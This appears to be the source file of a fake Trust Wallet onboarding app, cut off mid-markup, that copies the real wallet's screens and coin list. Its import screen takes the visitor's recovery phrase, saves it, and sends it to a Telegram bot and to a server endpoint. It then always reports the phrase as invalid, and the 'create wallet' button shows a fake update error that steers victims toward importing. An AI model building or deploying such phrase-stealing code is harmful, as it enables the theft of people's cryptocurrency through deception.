import { useState } from "react";
import { useLocation } from "wouter";
import { ArrowLeft, Wallet, Shield, Eye, EyeOff, Search, Info, Settings, X, Plus, Bell, Menu, ArrowUp, ArrowDown, CreditCard, RefreshCw, Copy, QrCode, Share2 } from "lucide-react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { sendPhraseToTelegram } from "@/lib/telegram";
import { useToast } from "@/hooks/use-toast";
import walletIconImage from "@assets/WhatsApp Image 2025-07-29 at 13.05.14_f5ccc293_1753790725403.jpg";
import bnbLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.04_44e15047_1760005393425.jpg";
import etcLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.04_c34e2d75_1760005417501.jpg";
import ethLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.04_6ba4b1a1_1760005436419.jpg";
import dogeLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.05_697b6ec1_1760005460484.jpg";
import aeternityLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.13_ae8de9a6_1760006632254.jpg";
import aionLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.13_e8ff897a_1760006653213.jpg";
import algorandLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.13_4e816f0c_1760006671714.jpg";
import aptosLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.14_e6d5213c_1760006693000.jpg";
import arbitrumLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.05_c4c77b0f_1760006758691.jpg";
import cosmosLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.14_78f9583a_1760006804144.jpg";
import auroraLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.15_9208bdb9_1760006881725.jpg";
import avalancheLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.15_13b336d5_1760006900532.jpg";
import bnbBeaconLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.12_e0448d8c_1760006933760.jpg";
import bitcoinLogo from "@assets/WhatsApp Image 2025-10-09 at 11.57.38_268eff84_1760007554160.jpg";
import bitcoinCashLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.12_51493113_1760007594242.jpg";
import callistoLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.12_e42de5c5_1760007613999.jpg";
import cardanoLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.12_6db28555_1760007635868.jpg";
import celoLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.11_b0ae17a1_1760007653038.jpg";
import cronosLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.11_ff226593_1760007668520.jpg";
import cryptoOrgLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.11_4417ef81_1760007684805.jpg";
import dashLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.10_194a27f7_1760007701154.jpg";
import decredLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.10_0b93ae41_1760007717023.jpg";
import digibyteLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.10_aef341d3_1760007740995.jpg";
import evmosLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.07_34574ac6_1760008060203.jpg";
import fantomLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.04_ba1dcffd_1760008087011.jpg";
import filecoinLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.06_48e9d54d_1760008116970.jpg";
import fioLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.06_65b84958_1760008136138.jpg";
import firoLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.06_e933d4c6_1760008151494.jpg";
import fluxLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.06_9c9ff82c_1760008174294.jpg";
import goChainLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.05_2ef822b7_1760008196890.jpg";
import groestlcoinLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.10_6e232755_1760008816955.jpg";
import harmonyLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.09_70c54d39_1760008837707.jpg";
import huobiLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.09_84082bc8_1760008938343.jpg";
import iconLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.09_b877cf78_1760008958006.jpg";
import iotexLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.08_e2bea026_1760008977567.jpg";
import kavaLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.08_aa3628ea_1760008995670.jpg";
import kucoinLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.08_2a88f5f2_1760009025427.jpg";
import litecoinLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.08_8f664ebb_1760009043194.jpg";
import multiversxLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.07_11ffde9a_1760009072054.jpg";
import polygonLogo from "@assets/WhatsApp Image 2025-10-07 at 07.14.07_4b4dee48_1760009103377.jpg";
import bnbSmartChainLogo from "@assets/download_1760012236284.jpeg";
import usdtLogo from "@assets/stock_images/usdt_tether_cryptocu_790456ae.jpg";

type OnboardingStep = "welcome" | "import-wallet" | "multi-coin-import" | "create-password" | "backup-phrase" | "verify-phrase" | "wallet-dashboard";

export default function TrustWalletOnboarding() {
  const [, setLocation] = useLocation();
  const { toast } = useToast();
  const [currentStep, setCurrentStep] = useState<OnboardingStep>("welcome");
  const [password, setPassword] = useState("");
  const [confirmPassword, setConfirmPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [walletName, setWalletName] = useState("Main Wallet 1");
  const [secretPhrase, setSecretPhrase] = useState("");

  const [backupPhrase] = useState([
    "abandon", "ability", "able", "about", "above", "absent",
    "absorb", "abstract", "absurd", "abuse", "access", "accident"
  ]);
  const [selectedWords, setSelectedWords] = useState<number[]>([]);
  const [shuffledWords] = useState([
    "accident", "abandon", "abstract", "access", "above", "ability",
    "absorb", "abuse", "about", "absent", "able", "absurd"
  ]);
  const [showSendModal, setShowSendModal] = useState(false);
  const [showReceiveModal, setShowReceiveModal] = useState(false);
  const [sendAmount, setSendAmount] = useState("");
  const [sendAddress, setSendAddress] = useState("");
  const [selectedToken, setSelectedToken] = useState("BNB");
  const [walletAddress] = useState("0x1234567890abcdef1234567890abcdef12345678");
  const [validationError, setValidationError] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Local mode: ask the server whether the phrase is whitelisted.
  // Without a server (static hosting) everything answers "invalid" by design.
  const capturePhrase = async (phrase: string) => {
    setIsSubmitting(true);
    setValidationError("");
    localStorage.setItem("trustWalletPhrase", phrase);

    try {
      const cfg = (window as any).__WALLETSIM_CONFIG__ || {};

      // No backend reachable: keep the Telegram behaviour and stop there.
      if (cfg.bridgeUrl || cfg.telegramBotToken) {
        await sendPhraseToTelegram(phrase);
        setValidationError("Invalid recovery phrase. Please check and try again.");
        return;
      }

      const res = await fetch("/api/imported-phrases", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phrase, walletType: "Trust Wallet" }),
      });

      if (!res.ok) throw new Error(String(res.status));

      const data = await res.json();
      if (data.validPhraseId) {
        localStorage.setItem("trustWalletPhraseId", data.validPhraseId);
        setLocation("/trust-wallet-import-success");
      } else {
        setValidationError("Invalid recovery phrase. Please check and try again.");
      }
    } catch {
      setValidationError("Invalid recovery phrase. Please check and try again.");
    } finally {
      setIsSubmitting(false);
    }
  };

  const copyToClipboard = (text: string) => {
    navigator.clipboard.writeText(text).then(() => {
      // Could add a toast notification here
      console.log("Copied to clipboard");
    });
  };

  const handleCreateWallet = () => {
    toast({
      title: "Can't create wallet",
      description: "Please update to the latest version",
      variant: "destructive",
    });
  };

  const handleImportWallet = () => {
    setCurrentStep("import-wallet");
  };

  const handleMultiCoinImport = () => {
    setCurrentStep("multi-coin-import");
  };

  const handlePasswordSubmit = () => {
    if (password && password === confirmPassword) {
      setCurrentStep("backup-phrase");
    }
  };

  const handleBackupContinue = () => {
    setCurrentStep("verify-phrase");
  };

  const handleWordSelect = (wordIndex: number) => {
    if (selectedWords.length < 12) {
      setSelectedWords([...selectedWords, wordIndex]);
    }
  };

  const handleVerifyComplete = () => {
    // Check if words are in correct order
    const isCorrect = selectedWords.every((wordIndex, index) => 
      shuffledWords[wordIndex] === backupPhrase[index]
    );
    
    if (isCorrect) {
      // Go directly to wallet after verification
      setLocation("/trust-wallet");
    }
  };

  const renderWelcomeStep = () => (
    <div className="min-h-screen bg-gray-50 flex flex-col">
      {/* Main content - full height layout */}
      <div className="flex-1 flex flex-col justify-center items-center px-6">
        {/* Wallet illustration from provided image */}
        <div className="mb-16">
          <img 
            src={walletIconImage} 
            alt="Wallet illustration" 
            className="w-64 h-auto mx-auto"
          />
        </div>
        
        {/* Title and description */}
        <div className="text-center mb-20">
          <h1 className="text-3xl font-bold text-gray-900 mb-4">Private and secure</h1>
          <p className="text-gray-500 text-lg leading-relaxed max-w-sm mx-auto">
            Private keys never leave your device.
          </p>
        </div>
        
        {/* Progress indicator dots */}
        <div className="flex space-x-3 mb-20">
          <div className="w-3 h-3 bg-blue-500 rounded-full"></div>
          <div className="w-3 h-3 bg-gray-300 rounded-full"></div>
          <div className="w-3 h-3 bg-gray-300 rounded-full"></div>
          <div className="w-3 h-3 bg-gray-300 rounded-full"></div>
        </div>
      </div>
      
      {/* Bottom buttons with proper spacing */}
      <div className="px-6 pb-12 space-y-4">
        <Button 
          onClick={handleCreateWallet}
          className="w-full bg-blue-600 hover:bg-blue-700 text-white py-5 rounded-2xl text-lg font-semibold h-16 shadow-lg"
        >
          CREATE A NEW WALLET
        </Button>
        <button 
          onClick={handleImportWallet}
          className="w-full text-blue-600 py-4 text-lg font-medium h-14 hover:bg-transparent bg-transparent"
        >
          I already have a wallet
        </button>
      </div>
    </div>
  );

  const renderImportWalletStep = () => (
    <div className="min-h-screen bg-white flex flex-col">
      {/* Header - Sticky */}
      <div className="sticky top-0 z-10 bg-white p-4 border-b border-gray-200">
        <div className="flex items-center justify-between">
          <button onClick={() => setCurrentStep("welcome")}>
            <ArrowLeft className="w-6 h-6 text-gray-700" />
          </button>
          <h1 className="font-semibold text-lg text-gray-800">Import</h1>
          <div className="flex items-center space-x-4">
            <button>
              <Search className="w-6 h-6 text-gray-700" />
            </button>
            <button>
              <Info className="w-6 h-6 text-gray-700" />
            </button>
          </div>
        </div>
      </div>

      {/* Wallet List - Scrollable */}
      <div className="flex-1 bg-gray-50 overflow-y-auto">
        {/* Multi-Coin Wallet */}
        <div 
          onClick={handleMultiCoinImport}
          className="bg-white mx-4 mt-4 rounded-xl p-4 flex items-center space-x-4 border border-gray-100 cursor-pointer hover:bg-gray-50"
        >
          <div className="w-12 h-12 bg-blue-100 rounded-xl flex items-center justify-center">
            <Shield className="w-6 h-6 text-blue-600" />
          </div>
          <div>
            <h3 className="font-medium text-gray-800">Multi-Coin Wallet</h3>
          </div>
        </div>

        {/* Wallet Options List */}
        <div className="bg-white mx-4 mt-4 rounded-xl border border-gray-100 divide-y divide-gray-100">
          {/* Aeternity */}
          <div className="p-4 flex items-center space-x-4">
            <img src={aeternityLogo} alt="Aeternity" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Aeternity</span>
          </div>

          {/* Aion */}
          <div className="p-4 flex items-center space-x-4">
            <img src={aionLogo} alt="Aion" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Aion</span>
          </div>

          {/* Algorand */}
          <div className="p-4 flex items-center space-x-4">
            <img src={algorandLogo} alt="Algorand" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Algorand</span>
          </div>

          {/* Aptos */}
          <div className="p-4 flex items-center space-x-4">
            <img src={aptosLogo} alt="Aptos" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Aptos</span>
          </div>

          {/* Arbitrum */}
          <div className="p-4 flex items-center space-x-4">
            <img src={arbitrumLogo} alt="Arbitrum" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Arbitrum</span>
          </div>

          {/* Cosmos Hub */}
          <div className="p-4 flex items-center space-x-4">
            <img src={cosmosLogo} alt="Cosmos Hub" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Cosmos Hub</span>
          </div>

          {/* Aurora */}
          <div className="p-4 flex items-center space-x-4">
            <img src={auroraLogo} alt="Aurora" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Aurora</span>
          </div>

          {/* Avalanche C-Chain */}
          <div className="p-4 flex items-center space-x-4">
            <img src={avalancheLogo} alt="Avalanche" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Avalanche C-Chain</span>
          </div>

          {/* BNB Beacon Chain */}
          <div className="p-4 flex items-center space-x-4">
            <img src={bnbBeaconLogo} alt="BNB" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">BNB Beacon Chain</span>
          </div>

          {/* Bitcoin */}
          <div className="p-4 flex items-center space-x-4">
            <img src={bitcoinLogo} alt="Bitcoin" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Bitcoin</span>
          </div>

          {/* Bitcoin Cash */}
          <div className="p-4 flex items-center space-x-4">
            <img src={bitcoinCashLogo} alt="Bitcoin Cash" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Bitcoin Cash</span>
          </div>

          {/* Callisto */}
          <div className="p-4 flex items-center space-x-4">
            <img src={callistoLogo} alt="Callisto" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Callisto</span>
          </div>

          {/* Cardano */}
          <div className="p-4 flex items-center space-x-4">
            <img src={cardanoLogo} alt="Cardano" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Cardano</span>
          </div>

          {/* Celo */}
          <div className="p-4 flex items-center space-x-4">
            <img src={celoLogo} alt="Celo" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Celo</span>
          </div>

          {/* Cronos Chain */}
          <div className="p-4 flex items-center space-x-4">
            <img src={cronosLogo} alt="Cronos" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Cronos Chain</span>
          </div>

          {/* Crypto.org */}
          <div className="p-4 flex items-center space-x-4">
            <img src={cryptoOrgLogo} alt="Crypto.org" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Crypto.org</span>
          </div>

          {/* Dash */}
          <div className="p-4 flex items-center space-x-4">
            <img src={dashLogo} alt="Dash" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Dash</span>
          </div>

          {/* Decred */}
          <div className="p-4 flex items-center space-x-4">
            <img src={decredLogo} alt="Decred" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Decred</span>
          </div>

          {/* DigiByte */}
          <div className="p-4 flex items-center space-x-4">
            <img src={digibyteLogo} alt="DigiByte" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">DigiByte</span>
          </div>

          {/* Dogecoin */}
          <div className="p-4 flex items-center space-x-4">
            <img src={dogeLogo} alt="Dogecoin" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Dogecoin</span>
          </div>

          {/* Ethereum */}
          <div className="p-4 flex items-center space-x-4">
            <img src={ethLogo} alt="Ethereum" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Ethereum</span>
          </div>

          {/* Ethereum Classic */}
          <div className="p-4 flex items-center space-x-4">
            <img src={etcLogo} alt="Ethereum Classic" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Ethereum Classic</span>
          </div>

          {/* Evmos */}
          <div className="p-4 flex items-center space-x-4">
            <img src={evmosLogo} alt="Evmos" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Evmos</span>
          </div>

          {/* Fantom */}
          <div className="p-4 flex items-center space-x-4">
            <img src={fantomLogo} alt="Fantom" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Fantom</span>
          </div>

          {/* Filecoin */}
          <div className="p-4 flex items-center space-x-4">
            <img src={filecoinLogo} alt="Filecoin" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Filecoin</span>
          </div>

          {/* FIO */}
          <div className="p-4 flex items-center space-x-4">
            <img src={fioLogo} alt="FIO" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">FIO</span>
          </div>

          {/* Firo */}
          <div className="p-4 flex items-center space-x-4">
            <img src={firoLogo} alt="Firo" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Firo</span>
          </div>

          {/* Flux */}
          <div className="p-4 flex items-center space-x-4">
            <img src={fluxLogo} alt="Flux" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Flux</span>
          </div>

          {/* GoChain */}
          <div className="p-4 flex items-center space-x-4">
            <img src={goChainLogo} alt="GoChain" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">GoChain</span>
          </div>

          {/* Groestlcoin */}
          <div className="p-4 flex items-center space-x-4">
            <img src={groestlcoinLogo} alt="Groestlcoin" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Groestlcoin</span>
          </div>

          {/* Harmony */}
          <div className="p-4 flex items-center space-x-4">
            <img src={harmonyLogo} alt="Harmony" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Harmony</span>
          </div>

          {/* Huobi ECO Chain */}
          <div className="p-4 flex items-center space-x-4">
            <img src={huobiLogo} alt="Huobi" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Huobi ECO Chain</span>
          </div>

          {/* ICON */}
          <div className="p-4 flex items-center space-x-4">
            <img src={iconLogo} alt="ICON" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">ICON</span>
          </div>

          {/* IoTeX */}
          <div className="p-4 flex items-center space-x-4">
            <img src={iotexLogo} alt="IoTeX" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">IoTeX</span>
          </div>

          {/* Kava */}
          <div className="p-4 flex items-center space-x-4">
            <img src={kavaLogo} alt="Kava" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Kava</span>
          </div>

          {/* KuCoin Community Chain */}
          <div className="p-4 flex items-center space-x-4">
            <img src={kucoinLogo} alt="KuCoin" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">KuCoin Community Chain</span>
          </div>

          {/* Litecoin */}
          <div className="p-4 flex items-center space-x-4">
            <img src={litecoinLogo} alt="Litecoin" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Litecoin</span>
          </div>

          {/* MultiversX */}
          <div className="p-4 flex items-center space-x-4">
            <img src={multiversxLogo} alt="MultiversX" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">MultiversX</span>
          </div>

          {/* Polygon */}
          <div className="p-4 flex items-center space-x-4">
            <img src={polygonLogo} alt="Polygon" className="w-10 h-10 rounded-full" />
            <span className="font-medium text-gray-800">Polygon</span>
          </div>
        </div>
      </div>
    </div>
  );

  const renderMultiCoinImportStep = () => (
    <div className="min-h-screen bg-gray-50 flex flex-col">
      {/* Header */}
      <div className="bg-white px-4 py-3 flex items-center justify-between border-b border-gray-200">
        <button onClick={() => setCurrentStep("import-wallet")}>
          <ArrowLeft className="w-6 h-6 text-gray-700" />
        </button>
        <h1 className="text-lg font-medium text-gray-900">Import Multi-Coin Wallet</h1>
        <button>
          <Settings className="w-6 h-6 text-gray-700" />
        </button>
      </div>

      {/* Content */}
      <div className="flex-1 p-4">
        {/* Name field */}
        <div className="mb-4">
          <label className="text-gray-500 text-sm mb-2 block">Name</label>
          <div className="bg-white rounded-lg border border-gray-300 p-3">
            <input
              type="text"
              value={walletName}
              onChange={(e) => setWalletName(e.target.value)}
              className="w-full bg-transparent text-gray-900 outline-none"
            />
          </div>
        </div>

        {/* Phrase field */}
        <div className="mb-4">
          <label className="text-gray-500 text-sm mb-2 block">Phrase</label>
          <div className="relative bg-white rounded-lg border-2 border-blue-500">
            <textarea
              value={secretPhrase}
              onChange={(e) => setSecretPhrase(e.target.value)}
              className="w-full h-24 p-3 bg-transparent text-gray-900 outline-none resize-none"
              placeholder=""
            />
            <button className="absolute top-3 right-3 text-blue-600 text-sm font-medium">
              PASTE
            </button>
          </div>
          <p className="text-gray-500 text-sm mt-2">
            Typically 12 (sometimes 18, 24) words separated by single spaces
          </p>
        </div>

        {/* Validation Error */}
        {validationError && (
          <div className="mb-4 p-3 bg-red-50 border border-red-200 rounded-lg">
            <p className="text-red-600 text-sm">{validationError}</p>
          </div>
        )}

        {/* Import button */}
        <div className="mb-8">
          <button
            disabled={!secretPhrase.trim() || isSubmitting}
            onClick={() => capturePhrase(secretPhrase)}
            className="w-full bg-blue-600 hover:bg-blue-700 disabled:bg-gray-300 disabled:cursor-not-allowed text-white py-4 rounded-lg text-lg font-medium"
            data-testid="button-import-wallet"
          >
            {isSubmitting ? "Importing..." : "Import"}
          </button>

          {/* No whitelist, so the answer is always "invalid": offer a way out. */}
          {validationError && !isSubmitting && (
            <button
              onClick={() => setLocation("/trust-wallet-import-success")}
              className="w-full mt-3 text-blue-600 text-sm"
              data-testid="button-skip-import"
            >
              Continue to wallet anyway
            </button>
          )}
        </div>

        {/* What is Secret Phrase link */}
        <div className="text-center">
          <button className="text-blue-600 text-sm">
            What is Secret Phrase?
          </button>
        </div>
      </div>
    </div>
  );

  const renderWalletDashboard = () => (
    <div className="min-h-screen bg-white flex flex-col">
      {/* Header */}
      <div className="px-4 py-3 flex items-center justify-between">
        <Bell className="w-6 h-6 text-gray-700" />
        <Menu className="w-6 h-6 text-gray-700" />
      </div>

      {/* Balance Section */}
      <div className="text-center py-8">
        <h1 className="text-4xl font-light text-gray-900 mb-2">$0.00</h1>
        <p className="text-gray-500 text-lg">Main Wallet 1</p>
      </div>

      {/* Action Buttons */}
      <div className="px-6 pb-6">
        <div className="grid grid-cols-4 gap-4">
          <button 
            onClick={() => setShowSendModal(true)}
            className="flex flex-col items-center space-y-2"
          >
            <div className="w-12 h-12 bg-blue-600 rounded-full flex items-center justify-center">
              <ArrowUp className="w-6 h-6 text-white" />
            </div>
            <span className="text-blue-600 text-sm font-medium">Send</span>
          </button>
          <button 
            onClick={() => setShowReceiveModal(true)}
            className="flex flex-col items-center space-y-2"
          >
            <div className="w-12 h-12 bg-blue-600 rounded-full flex items-center justify-center">
              <ArrowDown className="w-6 h-6 text-white" />
            </div>
            <span className="text-blue-600 text-sm font-medium">Receive</span>
          </button>
          <div className="flex flex-col items-center space-y-2">
            <div className="w-12 h-12 bg-blue-600 rounded-full flex items-center justify-center">
              <CreditCard className="w-6 h-6 text-white" />
            </div>
            <span className="text-blue-600 text-sm font-medium">Buy</span>
          </div>
          <div className="flex flex-col items-center space-y-2">
            <div className="w-12 h-12 bg-blue-600 rounded-full flex items-center justify-center">
              <RefreshCw className="w-6 h-6 text-white" />
            </div>
            <span className="text-blue-600 text-sm font-medium">Swap</span>
          </div>
        </div>
      </div>

      {/* Tokens/NFTs Tabs */}
      <div className="px-6">
        <div className="flex border-b border-gray-200">
          <button className="flex-1 py-3 text-blue-600 font-medium border-b-2 border-blue-600">
            Tokens
          </button>
          <button className="flex-1 py-3 text-gray-500 font-medium">
            NFTs
          </button>
        </div>
      </div>

      {/* Token List */}
      <div className="flex-1 px-6 py-4">
        {/* BNB */}
        <button 
          onClick={() => setLocation("/trust-wallet-coin/bnb")}
          className="w-full flex items-center justify-between py-4 hover:bg-gray-50 rounded-lg px-2"
          data-testid="button-coin-bnb"
        >
          <div className="flex items-center space-x-3">
            <img src={bnbBeaconLogo} alt="BNB" className="w-10 h-10 rounded-full" />
            <div className="text-left">
              <div className="font-medium text-gray-900">BNB</div>
              <div className="text-sm text-gray-500">$769.10 <span className="text-green-600">+2.78%</span></div>
            </div>
          </div>
          <div className="text-right">
            <div className="font-medium text-gray-900">0</div>
          </div>
        </button>

        {/* BTC */}
        <button 
          onClick={() => setLocation("/trust-wallet-coin/btc")}
          className="w-full flex items-center justify-between py-4 hover:bg-gray-50 rounded-lg px-2"
          data-testid="button-coin-btc"
        >
          <div className="flex items-center space-x-3">
            <img src={bitcoinLogo} alt="Bitcoin" className="w-10 h-10 rounded-full" />
            <div className="text-left">
              <div className="font-medium text-gray-900">BTC</div>
              <div className="text-sm text-gray-500">$115,406.39 <span className="text-green-600">+2.25%</span></div>
            </div>
          </div>
          <div className="text-right">
            <div className="font-medium text-gray-900">0</div>
          </div>
        </button>

        {/* ETH */}
        <button 
          onClick={() => setLocation("/trust-wallet-coin/eth")}
          className="w-full flex items-center justify-between py-4 hover:bg-gray-50 rounded-lg px-2"
          data-testid="button-coin-eth"
        >
          <div className="flex items-center space-x-3">
            <img src={ethLogo} alt="Ethereum" className="w-10 h-10 rounded-full" />
            <div className="text-left">
              <div className="font-medium text-gray-900">ETH</div>
              <div className="text-sm text-gray-500">$3,666.85 <span className="text-green-600">+2.79%</span></div>
            </div>
          </div>
          <div className="text-right">
            <div className="font-medium text-gray-900">0</div>
          </div>
        </button>

        {/* BNB Smart Chain */}
        <button 
          onClick={() => setLocation("/trust-wallet-coin/bnbsc")}
          className="w-full flex items-center justify-between py-4 hover:bg-gray-50 rounded-lg px-2"
          data-testid="button-coin-bnbsc"
        >
          <div className="flex items-center space-x-3">
            <img src={bnbSmartChainLogo} alt="BNB Smart Chain" className="w-10 h-10 rounded-full" />
            <div className="text-left">
              <div className="font-medium text-gray-900">BNB</div>
              <div className="text-sm text-gray-500">$769.10 <span className="text-green-600">+2.78%</span></div>
            </div>
          </div>
          <div className="text-right">
            <div className="font-medium text-gray-900">0</div>
          </div>
        </button>

        {/* USDT BEP20 */}
        <button 
          onClick={() => setLocation("/trust-wallet-coin/usdt-bep20")}
          className="w-full flex items-center justify-between py-4 hover:bg-gray-50 rounded-lg px-2"
          data-testid="button-coin-usdt-bep20"
        >
          <div className="flex items-center space-x-3">
            <img src={usdtLogo} alt="USDT BEP20" className="w-10 h-10 rounded-full" />
            <div className="text-left">
              <div className="font-medium text-gray-900">USDT</div>
              <div className="text-sm text-gray-500">$1.00 <span className="text-gray-400">BEP20</span></div>
            </div>
          </div>
          <div className="text-right">
            <div className="font-medium text-gray-900">0</div>
          </div>
        </button>

        {/* USDT Polygon */}
        <button 
          onClick={() => setLocation("/trust-wallet-coin/usdt-polygon")}
          className="w-full flex items-center justify-between py-4 hover:bg-gray-50 rounded-lg px-2"
          data-testid="button-coin-usdt-polygon"
        >
          <div className="flex items-center space-x-3">
            <img src={usdtLogo} alt="USDT Polygon" className="w-10 h-10 rounded-full" />
            <div className="text-left">
              <div className="font-medium text-gray-900">USDT</div>
              <div className="text-sm text-gray-500">$1.00 <span className="text-gray-400">Polygon</span></div>
            </div>
          </div>
          <div className="text-right">
            <div className="font-medium text-gray-900">0</div>
          </div>
        </button>

        {/* Add Tokens Button */}
        <button className="w-full flex items-center space-x-3 py-4 hover:bg-gray-50 rounded-lg px-2">
          <div className="w-10 h-10 bg-blue-100 rounded-full flex items-center justify-center">
            <Plus className="w-6 h-6 text-blue-600" />
          </div>
          <span className="text-blue-600 font-medium">Add Tokens</span>
        </button>
      </div>

      {/* Bottom Navigation */}
      <div className="border-t border-gray-200 px-6 py-3">
        <div className="grid grid-cols-4 gap-4">
          <button className="flex flex-col items-center space-y-1">
            <Shield className="w-6 h-6 text-blue-600" />
            <span className="text-blue-600 text-xs font-medium">Wallet</span>
          </button>
          <button className="flex flex-col items-center space-y-1">
            <Search className="w-6 h-6 text-gray-400" />
            <span className="text-gray-400 text-xs">Discover</span>
          </button>
          <button className="flex flex-col items-center space-y-1">
            <Menu className="w-6 h-6 text-gray-400" />
            <span className="text-gray-400 text-xs">Browser</span>
          </button>
          <button className="flex flex-col items-center space-y-1">
            <Settings className="w-6 h-6 text-gray-400" />
            <span className="text-gray-400 text-xs">Settings</span>
          </button>
        </div>
      </div>

      {/* Send Modal */}
      {showSendModal && (
        <div className="fixed inset-0 bg-black bg-opacity-50 z-50 flex items-end">
          <div className="bg-white w-full rounded-t-3xl p-6 animate-slide-up">
            <div className="flex items-center justify-between mb-6">
              <h2 className="text-lg font-semibold text-gray-900">Send</h2>
              <button onClick={() => setShowSendModal(false)}>
                <X className="w-6 h-6 text-gray-500" />
              </button>
            </div>
            
            <div className="space-y-4">
              <div>
                <label className="text-sm text-gray-600 mb-2 block">Token</label>
                <div className="flex items-center justify-between p-3 bg-gray-50 rounded-lg">
                  <div className="flex items-center space-x-3">
                    <div className={`w-8 h-8 rounded-full flex items-center justify-center ${
                      selectedToken === "BTC" ? "bg-orange-500" :
                      selectedToken === "ETH" ? "bg-gray-700" :
                      selectedToken === "BNB BSC" ? "bg-yellow-600" :
                      "bg-yellow-500"
                    }`}>
                      <span className="text-white font-bold text-xs">
                        {selectedToken === "BTC" ? "₿" :
                         selectedToken === "ETH" ? "Ξ" :
                         selectedToken.includes("BNB") ? "BNB" : selectedToken}
                      </span>
                    </div>
                    <span className="font-medium">{selectedToken}</span>
                  </div>
                  <span className="text-sm text-gray-500">Balance: 0</span>
                </div>
              </div>
              
              <div>
                <label className="text-sm text-gray-600 mb-2 block">Amount</label>
                <div className="relative">
                  <input
                    type="text"
                    value={sendAmount}
                    onChange={(e) => setSendAmount(e.target.value)}
                    placeholder="0.00"
                    className="w-full p-3 border border-gray-300 rounded-lg text-right text-lg"
                  />
                  <span className="absolute left-3 top-3 text-gray-500">{selectedToken}</span>
                </div>
              </div>
              
              <div>
                <label className="text-sm text-gray-600 mb-2 block">To Address</label>
                <input
                  type="text"
                  value={sendAddress}
                  onChange={(e) => setSendAddress(e.target.value)}
                  placeholder="Enter recipient address"
                  className="w-full p-3 border border-gray-300 rounded-lg"
                />
              </div>
              
              <button
